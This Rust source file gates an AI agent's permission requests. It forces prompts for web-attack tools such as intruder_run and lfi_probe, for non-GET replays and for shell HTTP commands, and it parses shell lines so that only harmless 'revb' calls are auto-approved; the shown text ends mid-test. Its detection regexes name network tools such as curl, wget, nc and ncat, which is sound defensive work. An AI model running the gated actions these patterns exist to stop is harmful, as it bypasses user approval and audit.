//! Port of `src/shared/risky-tools.ts` — which permission requests must always prompt the user.
//!
//! A permission request is the ACP `RequestPermissionRequest` JSON, taken as a
//! `serde_json::Value` (the shape rever-agent's `to_permission_request` builds):
//! `{ sessionId, toolCall: { toolCallId, title?, rawInput? }, options: [{ kind, name, optionId }] }`.

use std::sync::LazyLock;

use regex::{Captures, Regex};
use serde_json::{Value, json};
use url::Url;

// Tools whose side effects are destructive or high-volume enough that they must
// always prompt the user, regardless of the global auto-approve setting.
// Names match the registered tool ids.
pub const ALWAYS_RISKY_TOOLS: [&str; 7] = [
    "intruder_run",
    "burst_send",
    "race_probe",
    "payload_probe",
    "crlf_test",
    "path_probe",
    "lfi_probe",
];

// Replay-style tools are risky only for non-idempotent methods. A GET/HEAD
// replay is safe to auto-approve; a POST/PUT/DELETE replay on the user's live
// authenticated session is not.
pub const METHOD_GATED_TOOLS: [&str; 2] = ["replay_request", "repeater_send"];

fn is_safe_method(method: &str) -> bool {
    matches!(method.to_uppercase().as_str(), "GET" | "HEAD")
}

fn tool_call_of(req: &Value) -> Option<&Value> {
    req.get("toolCall")
}

fn raw_input_of(req: &Value) -> Option<&Value> {
    tool_call_of(req)?.get("rawInput")
}

/// JavaScript's `Number.prototype.toString`: plain digits from 1e-6 up to 1e21,
/// exponent form outside that. Rust and JavaScript both print the shortest
/// digits that round-trip, so only the layout needs matching.
fn js_number(x: f64) -> String {
    if x == 0.0 {
        return "0".to_owned(); // -0 prints as "0" too
    }
    if (1e-6..1e21).contains(&x.abs()) {
        return format!("{x}");
    }
    let text = format!("{x:e}");
    match text.split_once('e') {
        Some((mantissa, exponent)) if !exponent.starts_with('-') => {
            format!("{mantissa}e+{exponent}")
        }
        _ => text,
    }
}

/// JavaScript's `String(value)` for a parsed JSON value.
fn js_string(value: &Value) -> String {
    match value {
        Value::Null => "null".to_owned(),
        Value::Bool(b) => b.to_string(),
        Value::Number(n) => n.as_f64().map_or_else(|| n.to_string(), js_number),
        Value::String(s) => s.clone(),
        // Array.prototype.join prints a null element as nothing.
        Value::Array(items) => items
            .iter()
            .map(|item| template_text(Some(item)))
            .collect::<Vec<_>>()
            .join(","),
        Value::Object(_) => "[object Object]".to_owned(),
    }
}

/// What the TypeScript's `${field ?? ''}` prints. The field should be a string,
/// but the request is JSON from another process, so the other types are
/// rendered as JavaScript would render them.
fn template_text(value: Option<&Value>) -> String {
    match value {
        None | Some(Value::Null) => String::new(),
        Some(other) => js_string(other),
    }
}

// claude-agent-acp exposes no dedicated tool-name field on the permission
// request, so we match against the toolCallId and human title.
pub fn tool_haystack(req: &Value) -> String {
    let tc = tool_call_of(req);
    let field = |key: &str| template_text(tc.and_then(|tc| tc.get(key)));
    format!("{} {}", field("toolCallId"), field("title")).to_lowercase()
}

/// A character of a JSON string written by its number.
static JSON_ESCAPE_RE: LazyLock<Regex> = LazyLock::new(|| pattern(r"\\u([0-9a-f]{4})"));

/// What the lists of risky tools are looked up in: the [`tool_haystack`] and, when the
/// request is for a shell command, its words as the program receives them. A tool may
/// also be named inside a JSON argument (`run_steps`), so the escapes of JSON are undone.
fn risky_haystack(req: &Value) -> String {
    let title = template_text(tool_call_of(req).and_then(|tc| tc.get("title")));
    let command = raw_input_of(req)
        .and_then(shell_command_of)
        .unwrap_or(&title);
    let words = shell_words(command).join(" ").to_lowercase();
    let words = JSON_ESCAPE_RE.replace_all(&words, |escape: &Captures| {
        u32::from_str_radix(&escape[1], 16)
            .ok()
            .and_then(char::from_u32)
            .map_or_else(String::new, String::from)
    });
    format!("{} {words}", tool_haystack(req))
}

// Where a request field may live in a tool's input: top level, or inside the
// wrapper object each tool's schema uses (replay_request → overrides,
// repeater_send → modifications).
const INPUT_WRAPPERS: [&str; 3] = ["request", "overrides", "modifications"];

/// A key that is present counts even when its value is null, as in the
/// TypeScript (`!== undefined`): a top-level null hides the wrappers.
fn input_field<'a>(raw_input: &'a Value, key: &str) -> Option<&'a Value> {
    let o = raw_input.as_object()?;
    if let Some(v) = o.get(key) {
        return Some(v);
    }
    INPUT_WRAPPERS
        .iter()
        .find_map(|w| o.get(*w)?.as_object()?.get(key))
}

pub fn extract_method(raw_input: &Value) -> Option<&str> {
    input_field(raw_input, "method")?.as_str()
}

/// `new URL(raw).host`: the hostname, plus the port when it is not the scheme's default.
fn url_host(raw: &str) -> Option<String> {
    let url = Url::parse(raw).ok()?;
    let host = url.host_str().unwrap_or("");
    Some(match url.port() {
        Some(port) => format!("{host}:{port}"),
        None => host.to_owned(),
    })
}

pub fn extract_target_host(raw_input: &Value) -> Option<String> {
    // path_probe/lfi_probe target a base URL under `baseUrl`, not `url`.
    let url = input_field(raw_input, "url")
        .filter(|v| !v.is_null())
        .or_else(|| input_field(raw_input, "baseUrl"));
    if let Some(url) = url.and_then(Value::as_str) {
        return url_host(url);
    }
    if let Some(host) = input_field(raw_input, "host").and_then(Value::as_str) {
        return Some(host.to_owned());
    }
    let words = shell_words(shell_command_of(raw_input)?).join(" ");
    url_host(COMMAND_URL_RE.find(&words)?.as_str())
}

// Shell commands that send HTTP themselves (Bash → curl / wget / inline
// Python or Node). They skip the rever tools' scope check, approval prompt and
// audit trail, so any such command is gated under this pseudo tool id.
pub const SHELL_HTTP_TOOL: &str = "shell_http";

/// JavaScript's `\s`, as the inside of a character class. The regex crate's
/// `\s` differs by two characters: U+FEFF is whitespace only in JavaScript,
/// U+0085 only in Rust.
const JS_SPACE: &str = r"\t\n\x0B\x0C\r \u{A0}\u{1680}\u{2000}-\u{200A}\u{2028}\u{2029}\u{202F}\u{205F}\u{3000}\u{FEFF}";

/// The TypeScript's `(?:^|[;&|(`]|\$\()` under the `m` flag. The regex crate's
/// multi-line `^` only knows `\n`, so JavaScript's four line terminators are
/// spelled out; consuming one instead of looking behind it does not change
/// whether the pattern matches.
const COMMAND_POSITION: &str = r"(?:\A|[\n\r\u{2028}\u{2029};&|(`]|\$\()";

fn pattern(source: &str) -> Regex {
    Regex::new(source).expect("built-in pattern compiles")
}

// An HTTP client in command position: line start or after ; & | ( ` $( —
// so `grep curl src/` (curl as an argument) does not match.
// The TypeScript ends with the lookahead `(?=\s|$)`; without lookaround the
// same test is "a whitespace character or the end of the text follows".
static SHELL_HTTP_CLIENT_RE: LazyLock<Regex> = LazyLock::new(|| {
    pattern(&format!(
        r"{COMMAND_POSITION}[{JS_SPACE}]*(?:sudo[{JS_SPACE}]+|env[{JS_SPACE}]+)?(?:curl|wget|xh|https?|ncat|nc)(?:[{JS_SPACE}]|\z)"
    ))
});

// `(?-u:\b)` is JavaScript's ASCII-only word boundary.
static INLINE_SCRIPT_HTTP_RE: LazyLock<Regex> = LazyLock::new(|| {
    pattern(&format!(
        r"{COMMAND_POSITION}[{JS_SPACE}]*(?:python3?|node|bun|deno)(?-u:\b)[^;&|]*(?-u:\b)(?:requests|urllib|httpx|aiohttp|fetch|axios|https?\.request)(?-u:\b)"
    ))
});

static COMMAND_URL_RE: LazyLock<Regex> =
    LazyLock::new(|| pattern(&format!(r#"https?://[^{JS_SPACE}'"`)]+"#)));

pub fn shell_command_of(raw_input: &Value) -> Option<&str> {
    raw_input.as_object()?.get("command")?.as_str()
}

pub fn is_shell_http_command(command: &str) -> bool {
    SHELL_HTTP_CLIENT_RE.is_match(command) || INLINE_SCRIPT_HTTP_RE.is_match(command)
}

fn is_shell_http_request(req: &Value) -> bool {
    raw_input_of(req)
        .and_then(shell_command_of)
        .is_some_and(is_shell_http_command)
}

// Returns the matched risky tool id, or None when the request may be
// auto-approved. Method-gated tools return their id only for non-idempotent
// methods; an unknown method is treated as risky (fail safe). In a shell command it
// always is: the input of the shell holds no method of the call.
pub fn matched_risky_tool(req: &Value) -> Option<&'static str> {
    if is_shell_http_request(req) {
        return Some(SHELL_HTTP_TOOL);
    }
    let hay = risky_haystack(req);
    if let Some(t) = ALWAYS_RISKY_TOOLS.into_iter().find(|t| hay.contains(t)) {
        return Some(t);
    }
    METHOD_GATED_TOOLS.into_iter().find(|t| {
        hay.contains(t)
            && !raw_input_of(req)
                .filter(|input| shell_command_of(input).is_none())
                .and_then(extract_method)
                .is_some_and(is_safe_method)
    })
}

/// A program a pipe may lead into. It reads what `revb` printed and nothing else, so
/// what it may be given is listed here and every other word is refused: most of these
/// programs also have options that open a file, and `sort` can write one.
struct Reader {
    name: &'static str,
    /// Short options that stand alone.
    flags: &'static str,
    /// Short options that take a value, in the same word or in the next one.
    valued: &'static str,
    /// Whether one word is a pattern or a filter. Any other word would name a file.
    has_pattern: bool,
}

// The `grep` may be ugrep: the shell of the Claude CLI has a function of that name that
// runs it. The options below only read the pipe in ugrep and in the `grep` of macOS. No
// digit is one of them: ugrep takes `-1` to `-9` as the depth of a folder search.
const OUTPUT_READERS: [Reader; 8] = [
    Reader::new("head", "0123456789qv", "cn", false),
    Reader::new("tail", "0123456789qrv", "cn", false),
    Reader::new("wc", "clmwL", "", false),
    Reader::new("sort", "bcCdfghiMnrsuV", "kt", false),
    Reader::new("uniq", "cdiu", "fs", false),
    Reader::new("cut", "ns", "bcdf", false),
    Reader::new("grep", "achilnoqsvwxEFGHLP", "ABCem", true),
    Reader::new("jq", "acejnrsCMRS", "", true),
];

/// The words of the `jq` language that reach past its input, to the environment or a file.
const JQ_OUTSIDE: [&str; 6] = [
    "env",
    "ENV",
    "import",
    "include",
    "input_filename",
    "modulemeta",
];

impl Reader {
    const fn new(
        name: &'static str,
        flags: &'static str,
        valued: &'static str,
        has_pattern: bool,
    ) -> Self {
        Self {
            name,
            flags,
            valued,
            has_pattern,
        }
    }

    /// Whether the reader, given these words, reads its input and nothing else.
    fn reads_only_its_input(&self, words: &[String]) -> bool {
        let mut words = words.iter();
        let mut pattern_open = self.has_pattern;
        while let Some(word) = words.next() {
            let Some(options) = word.strip_prefix('-').filter(|rest| !rest.is_empty()) else {
                if !pattern_open {
                    return false;
                }
                pattern_open = false;
                if self.name == "jq" {
                    if !is_plain_filter(word) {
                        return false;
                    }
                    continue;
                }
                // The `grep` of macOS takes every word after the pattern for a file.
                return words.next().is_none();
            };
            let mut options = options.chars();
            while let Some(option) = options.next() {
                if self.valued.contains(option) {
                    // `grep -e` gives the pattern, so a bare word is a file from here on.
                    pattern_open &= option != 'e';
                    // `grep -C` takes its number in the same word only: the `grep` of
                    // macOS 12 reads the next word as the pattern, and the one after it
                    // as a file.
                    if options.as_str().is_empty() && (option == 'C' || words.next().is_none()) {
                        return false;
                    }
                    break;
                }
                if !self.flags.contains(option) {
                    return false;
                }
            }
        }
        true
    }
}

/// Whether a `jq` filter only works on the input: none of its words, inside strings too,
/// is one of [`JQ_OUTSIDE`]. A field of that name (`.env`) is refused with them.
fn is_plain_filter(filter: &str) -> bool {
    !filter
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '_')
        .any(|word| JQ_OUTSIDE.contains(&word))
}

/// Redirections of stderr and of stdout to the void, as the CLI's guidance writes them.
const HARMLESS_REDIRECTS: [&str; 3] = ["2>&1", "2>/dev/null", ">/dev/null"];

/// Stands in for a character inside quotes, where the shell takes every character as
/// itself.
const QUOTED: char = '\u{1}';

/// `command` with every character inside quotes replaced by [`QUOTED`], so a look for
/// a character the shell acts on sees only those it would act on. It has just as many
/// characters as `command`: a position in one is the same position in the other.
/// `None` when a quote is left open, or the shell would make something else of a
/// character: a `$` or a backtick in double quotes, and outside quotes everything that
/// is not in [`is_bare_char`]. There bash and zsh do not always agree either.
fn mask_quotes(command: &str) -> Option<String> {
    if command.contains('\0') {
        return None;
    }
    let mut masked = String::with_capacity(command.len());
    let mut quote: Option<char> = None;
    let mut chars = command.chars();
    while let Some(c) = chars.next() {
        match (quote, c) {
            (None, '\'' | '"') => {
                quote = Some(c);
                masked.push(QUOTED);
            }
            // A backslash outside quotes makes the next character literal, so an
            // escaped quote opens nothing: reading it as a quote would hide what
            // the shell runs between it and the next one.
            (None, '\\') => {
                chars.next()?;
                masked.push(QUOTED);
                masked.push(QUOTED);
            }
            // The one use of braces that both shells leave as it is.
            (None, '{') if chars.as_str().starts_with('}') => {
                chars.next();
                masked.push_str("{}");
            }
            // zsh puts the path of a program in place of a word like `=ls`.
            (None, '=') if !masked.ends_with(is_plain_argument_char) || masked.ends_with(' ') => {
                return None;
            }
            // A `~` is the home folder, and with more behind it whatever the shell knows.
            // Behind an empty quote only zsh takes it for the folder.
            (None, '~')
                if masked.ends_with(QUOTED)
                    || chars.as_str().starts_with(|next| !"/ \t;&|".contains(next)) =>
            {
                return None;
            }
            (None, c) if is_bare_char(c) => masked.push(c),
            (None, _) => return None,
            (Some(open), c) if c == open => {
                quote = None;
                masked.push(QUOTED);
            }
            (Some('"'), '$' | '`') => return None,
            (Some('"'), '\\') => {
                chars.next()?;
                masked.push(QUOTED);
                masked.push(QUOTED);
            }
            (Some(_), _) => masked.push(QUOTED),
        }
    }
    quote.is_none().then_some(masked)
}

/// Where in bytes the `at`-th character of `text` begins; the length once `at` is past
/// the end.
fn byte_at(text: &str, at: usize) -> usize {
    text.char_indices()
        .map(|(offset, _)| offset)
        .nth(at)
        .unwrap_or(text.len())
}

/// The line between its `;` and `&&`, trimmed and without the empty part behind a last
/// `;`. `masked` is the line from [`mask_quotes`], so a separator inside quotes does not
/// cut.
fn cut_at_separators<'a>(command: &'a str, masked: &str) -> Vec<&'a str> {
    let masked: Vec<char> = masked.chars().collect();
    let mut parts = Vec::new();
    let mut from = 0;
    let mut at = 0;
    while at < masked.len() {
        let separator = if masked[at] == ';' {
            1
        } else if masked[at] == '&' && masked.get(at + 1) == Some(&'&') {
            2
        } else {
            at += 1;
            continue;
        };
        parts.push(command[byte_at(command, from)..byte_at(command, at)].trim());
        from = at + separator;
        at = from;
    }
    parts.push(command[byte_at(command, from)..].trim());
    parts.pop_if(|part| part.is_empty());
    parts
}

/// The parts of a shell line that are each the app's own work, in order; `None` as
/// soon as one is not. The line is cut at every `;` and `&&` outside quotes.
pub fn own_cli_parts(command: &str) -> Option<Vec<&str>> {
    let command = command.trim_matches([' ', '\t', '\n']);
    // bash runs nothing of a line that ends in `&&`, zsh runs what stands before it.
    let masked = mask_quotes(command).filter(|masked| !masked.ends_with('&'))?;
    let parts = cut_at_separators(command, &masked);
    parts.iter().all(|part| is_own_part(part)).then_some(parts)
}

/// Whether the app may run this shell line by itself. Every part of it has to be a
/// `revb` command that runs without asking ([`OPEN_SUBCOMMANDS`]), an `echo` of plain
/// words or a `cd` to a plain folder, and one of them a `revb` command. The wrappers the
/// CLI's own guidance puts around a command make no difference: at the end a harmless
/// redirection, or a pipe into a program that only reads that pipe ([`Reader`]). Inside
/// quotes a character is only itself, so the JSON of a call may stand on several lines.
/// A line break inside one of its strings has to be written `\n`: a raw one is not JSON,
/// and a call that cannot be read is the user's to approve. So is anything else: a
/// program that acts, a file, a heredoc.
pub fn own_cli_line(command: &str) -> bool {
    own_cli_parts(command)
        .is_some_and(|parts| parts.iter().any(|part| part_revb_command(part).is_some()))
}

fn is_own_part(part: &str) -> bool {
    if let Some(folder) = part.strip_prefix("cd ").map(str::trim) {
        return is_plain_folder(folder);
    }
    if let Some(words) = part.strip_prefix("echo ") {
        return is_plain_words(words.trim());
    }
    part_revb_command(part).is_some()
}

/// The characters of a masked line the shell acts on.
fn is_shell_syntax(c: char) -> bool {
    matches!(c, ';' | '|' | '&' | '>')
}

/// What may stand outside quotes: the syntax this file reads, blanks, and characters that
/// are themselves in every shell. A `#`, a line break or a glob is not among them.
fn is_bare_char(c: char) -> bool {
    is_shell_syntax(c) || matches!(c, '\t' | '/') || is_plain_argument_char(c)
}

/// The subcommands of `revb` that run without asking, next to `call`. They print what
/// revb and the app say of themselves or open an address. Every other one asks until it
/// is added here: `run` and `eval` read a file, `install`, `uninstall` and `upgrade`
/// change this computer.
const OPEN_SUBCOMMANDS: [&str; 8] = [
    "--help", "-h", "skill", "list", "--list", "describe", "endpoint", "md",
];

/// Whether a `revb` command is one of [`OPEN_SUBCOMMANDS`] or a call that can be read.
fn runs_without_asking(command: &str) -> bool {
    match revb_words(command).get(1).map(String::as_str) {
        // Bare `revb` prints its usage.
        None => true,
        Some("call") => call_of(command).is_some(),
        Some(subcommand) => OPEN_SUBCOMMANDS.contains(&subcommand),
    }
}

/// The `revb` command inside one part of a line ([`own_cli_line`]), without wrappers.
/// `None` for one the user has to approve, too.
pub fn part_revb_command(part: &str) -> Option<&str> {
    let masked = mask_quotes(part)?;
    let core = without_readers(part, &masked);
    let first = core.split_whitespace().next()?;
    // Bare `revb` resolves through the app's PATH and an absolute path names one
    // program. A relative path would run whatever sits in the folder a `cd` named.
    // So would an absolute one on Windows: what a page saved as `revb.exe` can be run there
    // as it is, and `//host/share` is a folder of another computer.
    let is_revb = match first {
        "revb" => true,
        other => {
            !cfg!(windows) && other.starts_with('/') && other.rsplit('/').next() == Some("revb")
        }
    };
    let command = &part[..byte_at(part, core.chars().count())];
    (is_revb && !core.chars().any(is_shell_syntax) && runs_without_asking(command))
        .then_some(command)
}

/// `masked` without the redirections and readers at its end. `part` is the same text
/// before [`mask_quotes`].
fn without_readers<'a>(part: &str, masked: &'a str) -> &'a str {
    let mut rest = masked;
    // The last wrapper comes off first; a `revb` call cannot end with one of these.
    loop {
        let end = rest.trim_end();
        let unwrapped = HARMLESS_REDIRECTS
            .iter()
            .find_map(|redirect| end.strip_suffix(redirect))
            .filter(|before| before.ends_with([' ', '\t']))
            .or_else(|| {
                let (command, reader) = end.rsplit_once('|')?;
                let from = byte_at(part, command.chars().count() + 1);
                let to = byte_at(part, end.chars().count());
                (!reader.contains(is_shell_syntax) && is_reader(&part[from..to])).then_some(command)
            });
        match unwrapped {
            Some(unwrapped) if unwrapped.len() < rest.len() => rest = unwrapped.trim_end(),
            _ => break,
        }
    }
    rest
}

/// Whether `text` is one of [`OUTPUT_READERS`] with nothing it may not be given.
fn is_reader(text: &str) -> bool {
    let words = shell_words(text);
    words.split_first().is_some_and(|(program, words)| {
        OUTPUT_READERS
            .iter()
            .any(|reader| reader.name == program && reader.reads_only_its_input(words))
    })
}

/// The words of `text` as the shell hands them to a program: `'-o'` and `-\o` are both
/// `-o`. Exact for a text that [`mask_quotes`] could read, a guess for any other.
fn shell_words(text: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut word: Option<String> = None;
    let mut quote = None;
    let mut chars = text.chars();
    while let Some(c) = chars.next() {
        let c = match (quote, c) {
            (None, ' ' | '\t') => {
                words.extend(word.take());
                continue;
            }
            (None, '\'' | '"') => {
                quote = Some(c);
                word.get_or_insert_default();
                continue;
            }
            (Some(open), c) if c == open => {
                quote = None;
                continue;
            }
            (None | Some('"'), '\\') => match chars.next() {
                // The shell joins the two lines.
                Some('\n') | None => continue,
                Some(c) => {
                    if quote.is_some() && !matches!(c, '"' | '\\' | '$' | '`') {
                        word.get_or_insert_default().push('\\');
                    }
                    c
                }
            },
            (_, c) => c,
        };
        word.get_or_insert_default().push(c);
    }
    words.extend(word);
    words
}

/// The words of a `revb` command ([`part_revb_command`]) as revb reads them, its own name
/// first: it takes a `--no-launch` out wherever that stands.
pub fn revb_words(command: &str) -> Vec<String> {
    let mut words = shell_words(command);
    words.retain(|word| word != "--no-launch");
    words
}

/// The `revb` command a line holds, when it holds exactly one ([`own_cli_line`]).
pub fn own_cli_command(command: &str) -> Option<&str> {
    let parts = own_cli_parts(command)?;
    let mut commands = parts.iter().filter_map(|part| part_revb_command(part));
    let only = commands.next()?;
    commands.next().is_none().then_some(only)
}

/// Whether the app may run this shell line by itself ([`own_cli_line`]).
pub fn is_own_cli(command: &str) -> bool {
    own_cli_line(command)
}

/// Every `revb call` on a line the app may run by itself: the tool each names and the
/// JSON it was given (`None` when the arguments are flags).
pub fn own_cli_calls(command: &str) -> Vec<(String, Option<Value>)> {
    own_cli_parts(command)
        .unwrap_or_default()
        .iter()
        .filter_map(|part| call_of(part_revb_command(part)?))
        .collect()
}

/// The first `revb call` on a line ([`own_cli_calls`]).
pub fn own_cli_call(command: &str) -> Option<(String, Option<Value>)> {
    own_cli_calls(command).into_iter().next()
}

/// The tool and the argument of a `revb call`, read with the parser revb uses, so that
/// both take the same one of two equal keys. `None` for another command and for an
/// argument that is neither flags nor one JSON object.
fn call_of(command: &str) -> Option<(String, Option<Value>)> {
    let words = revb_words(command);
    let [_, call, tool, argument @ ..] = words.as_slice() else {
        return None;
    };
    if call != "call" {
        return None;
    }
    let args = match argument {
        [] => Some(json!({})),
        // Only the tool's schema tells what flags mean.
        [flag, ..] if flag.starts_with("--") => None,
        [json] => Some(serde_json::from_str(json).ok().filter(Value::is_object)?),
        _ => return None,
    };
    Some((tool.clone(), args))
}

/// The tool of the first `revb call` among the words of a line, also of a line the user
/// has to approve, whose words are then a guess ([`shell_words`]). A `revb call` inside
/// one word, as in a search pattern, is none.
pub fn called_tool(line: &str) -> Option<String> {
    revb_words(line).windows(3).find_map(|words| match words {
        [program, call, tool] if program.ends_with("revb") && call == "call" => Some(tool.clone()),
        _ => None,
    })
}

/// `text` without one pair of matching quotes around it.
fn without_quotes(text: &str) -> &str {
    text.strip_prefix('"')
        .and_then(|text| text.strip_suffix('"'))
        .or_else(|| {
            text.strip_prefix('\'')
                .and_then(|text| text.strip_suffix('\''))
        })
        .unwrap_or(text)
}

/// Words an `echo` may print: plain characters, optionally inside one pair of quotes.
fn is_plain_words(words: &str) -> bool {
    let words = without_quotes(words);
    !words.is_empty() && words.chars().all(is_plain_argument_char)
}

/// A folder a `cd` may name: plain characters, optionally inside one pair of quotes.
fn is_plain_folder(folder: &str) -> bool {
    let unquoted = without_quotes(folder);
    // To look at a folder of another computer is to send it the login of this user.
    let elsewhere = cfg!(windows) && unquoted.starts_with("//");
    !unquoted.is_empty()
        && !elsewhere
        && unquoted
            .chars()
            .all(|c| c == '/' || is_plain_argument_char(c))
}

/// Letters, digits and the punctuation a path, a number or a search word is made of:
/// no quotes, so nothing here can open a subshell or run a second command.
fn is_plain_argument_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || " -._~+@,=:%".contains(c) || !c.is_ascii() && c.is_alphanumeric()
}

pub fn is_risky_tool_request(req: &Value) -> bool {
    matched_risky_tool(req).is_some()
}

// Gated = any tool on either list, whatever the method. These must never be
// answered with allow_always: claude-agent-acp turns that into a session rule
// for the tool name, after which it stops asking — so one approval (or one
// auto-approved GET replay) would silently disable the prompt for every later
// call, POSTs included.
pub fn gated_tool_name(req: &Value) -> Option<&'static str> {
    if is_shell_http_request(req) {
        return Some(SHELL_HTTP_TOOL);
    }
    let hay = risky_haystack(req);
    ALWAYS_RISKY_TOOLS
        .into_iter()
        .chain(METHOD_GATED_TOOLS)
        .find(|t| hay.contains(t))
}

/// Whether a yes may only be for this one request: it is for a gated tool, or it has
/// `revb` in it. Codex keeps an "always" as a rule for every line that begins the
/// same way, and a call of a gated tool can be one of those.
pub fn is_gated_tool_request(req: &Value) -> bool {
    gated_tool_name(req).is_some() || risky_haystack(req).contains("revb")
}

/// Whether the request is for more than its shell line: codex-acp puts the wider sandbox
/// permissions a line asks for, or the address of a network approval, beside `command`.
pub fn asks_for_more_than_the_line(req: &Value) -> bool {
    raw_input_of(req).is_some_and(|input| {
        ["additionalPermissions", "url"]
            .into_iter()
            .any(|field| input.get(field).is_some_and(|value| !value.is_null()))
    })
}

/// The gated tool that "allow for this session" covers on this request: the request is
/// one call of that tool and nothing else. For a shell line that means its only `revb`
/// command ([`own_cli_command`]). `None` for every other line, and for one that comes with
/// [more](asks_for_more_than_the_line): it is asked about each time.
pub fn session_grant_tool(req: &Value) -> Option<&'static str> {
    let tool = gated_tool_name(req)?;
    let called = match raw_input_of(req).and_then(shell_command_of) {
        Some(_) if asks_for_more_than_the_line(req) => return None,
        Some(line) => call_of(own_cli_command(line)?)?.0,
        None => template_text(tool_call_of(req)?.get("title")),
    };
    (called == tool).then_some(tool)
}

fn options(req: &Value) -> &[Value] {
    req.get("options")
        .and_then(Value::as_array)
        .map_or(&[], Vec::as_slice)
}

fn kind(option: &Value) -> &str {
    option.get("kind").and_then(Value::as_str).unwrap_or("")
}

fn option_id(option: &Value) -> Option<&str> {
    option.get("optionId")?.as_str()
}

fn option_of_kind<'a>(req: &'a Value, wanted: &str) -> Option<&'a str> {
    option_id(options(req).iter().find(|o| kind(o) == wanted)?)
}

/// The first option whose kind starts with `prefix`, else the first option, else "".
fn option_with_prefix(req: &Value, prefix: &str) -> String {
    let all = options(req);
    all.iter()
        .find(|o| kind(o).starts_with(prefix))
        .and_then(option_id)
        .or_else(|| all.first().and_then(option_id))
        .unwrap_or("")
        .to_owned()
}

pub fn find_reject_option(req: &Value) -> String {
    option_with_prefix(req, "reject")
}

// The allow option to use when approving: allow_once for gated tools,
// otherwise allow_always (so ordinary tools don't re-prompt every call).
pub fn choose_allow_option(req: &Value) -> String {
    if is_gated_tool_request(req) {
        allow_once_option(req)
    } else {
        allow_option(req, "allow_always")
    }
}

/// The allow option for this one request. Codex keeps an "always" as a rule for every
/// line that begins the same way, and those lines are not asked about any more.
pub fn allow_once_option(req: &Value) -> String {
    allow_option(req, "allow_once")
}

fn allow_option(req: &Value, preferred: &str) -> String {
    // An empty id is falsy in the TypeScript and falls through too.
    match option_of_kind(req, preferred) {
        Some(id) if !id.is_empty() => id.to_owned(),
        _ => option_with_prefix(req, "allow"),
    }
}

// Downgrades an explicit "Always Allow" pick on a gated tool to allow_once.
pub fn sanitize_selection(req: &Value, picked_id: &str) -> String {
    let picked_always = || {
        options(req)
            .iter()
            .find(|o| option_id(o) == Some(picked_id))
            .is_some_and(|o| kind(o) == "allow_always")
    };
    if !is_gated_tool_request(req) || !picked_always() {
        return picked_id.to_owned();
    }
    option_of_kind(req, "allow_once")
        .unwrap_or(picked_id)
        .to_owned()
}

// Main-process answer when the renderer prompt can't be reached: never let a
// risky action through unseen.
pub fn fallback_option(req: &Value) -> String {
    if is_risky_tool_request(req) {
        find_reject_option(req)
    } else {
        choose_allow_option(req)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // claude-agent-acp의 실제 옵션 세트 (acp-agent.js canUseTool)
    fn acp_options() -> Value {
        json!([
            { "kind": "allow_always", "name": "Always Allow", "optionId": "allow_always" },
            { "kind": "allow_once", "name": "Allow", "optionId": "allow" },
            { "kind": "reject_once", "name": "Reject", "optionId": "reject" }
        ])
    }

    fn req_with(tool_call_id: &str, title: &str, raw_input: Value) -> Value {
        json!({
            "sessionId": "s",
            "options": acp_options(),
            "toolCall": { "toolCallId": tool_call_id, "title": title, "rawInput": raw_input }
        })
    }

    /// The TypeScript helper's two-argument form: no rawInput at all.
    fn req(tool_call_id: &str, title: &str) -> Value {
        json!({
            "sessionId": "s",
            "options": acp_options(),
            "toolCall": { "toolCallId": tool_call_id, "title": title }
        })
    }

    // claude-agent-acp는 Bash 호출의 title을 명령어 자체로, rawInput을 {command}로 보낸다
    fn bash(command: &str) -> Value {
        req_with(
            "toolu_1",
            command,
            json!({ "command": command, "description": "d" }),
        )
    }

    #[test]
    fn always_risky_tools_match_regardless_of_method() {
        assert_eq!(
            matched_risky_tool(&req("intruder_run", "Intruder")),
            Some("intruder_run")
        );
        assert_eq!(
            matched_risky_tool(&req("x", "Running burst_send")),
            Some("burst_send")
        );
    }

    #[test]
    fn method_gated_tools_pass_as_safe_for_get_and_head() {
        assert_eq!(
            matched_risky_tool(&req_with("replay_request", "t", json!({ "method": "GET" }))),
            None
        );
        assert_eq!(
            matched_risky_tool(&req_with("x", "repeater_send", json!({ "method": "head" }))),
            None
        );
    }

    #[test]
    fn method_gated_tools_match_as_risky_for_non_idempotent_methods() {
        assert_eq!(
            matched_risky_tool(&req_with(
                "x",
                "replay_request",
                json!({ "method": "POST" })
            )),
            Some("replay_request")
        );
        assert_eq!(
            matched_risky_tool(&req_with(
                "x",
                "repeater_send",
                json!({ "request": { "method": "DELETE" } })
            )),
            Some("repeater_send")
        );
    }

    #[test]
    fn reads_overrides_and_modifications_method_of_real_tool_schemas() {
        assert_eq!(
            matched_risky_tool(&req_with(
                "x",
                "replay_request",
                json!({ "overrides": { "method": "GET" } })
            )),
            None
        );
        assert_eq!(
            matched_risky_tool(&req_with(
                "x",
                "replay_request",
                json!({ "overrides": { "method": "POST" } })
            )),
            Some("replay_request")
        );
        assert_eq!(
            matched_risky_tool(&req_with(
                "x",
                "repeater_send",
                json!({ "modifications": { "method": "get" } })
            )),
            None
        );
        assert_eq!(
            matched_risky_tool(&req_with(
                "x",
                "repeater_send",
                json!({ "modifications": { "method": "PUT" } })
            )),
            Some("repeater_send")
        );
    }

    #[test]
    fn unknown_method_is_safely_treated_as_risky() {
        assert_eq!(
            matched_risky_tool(&req_with("x", "replay_request", json!({}))),
            Some("replay_request")
        );
        assert_eq!(
            matched_risky_tool(&req("x", "replay_request")),
            Some("replay_request")
        );
    }

    #[test]
    fn tools_not_in_risky_list_do_not_match() {
        assert_eq!(matched_risky_tool(&req("list_requests", "List")), None);
        assert!(!is_risky_tool_request(&req("x", "browser_snapshot")));
    }

    #[test]
    fn reads_both_flat_and_nested_method() {
        assert_eq!(extract_method(&json!({ "method": "POST" })), Some("POST"));
        assert_eq!(
            extract_method(&json!({ "request": { "method": "PUT" } })),
            Some("PUT")
        );
        assert_eq!(extract_method(&json!({})), None);
        assert_eq!(extract_method(&Value::Null), None);
    }

    #[test]
    fn true_for_gated_tools_regardless_of_method() {
        assert!(is_gated_tool_request(&req_with(
            "x",
            "repeater_send",
            json!({ "modifications": { "method": "GET" } })
        )));
        assert!(is_gated_tool_request(&req("x", "intruder_run")));
        assert!(!is_gated_tool_request(&req("x", "list_requests")));
    }

    #[test]
    fn running_curl_or_wget_is_risky_regardless_of_method() {
        assert_eq!(
            matched_risky_tool(&bash("curl -s -X POST http://localhost:8779/")),
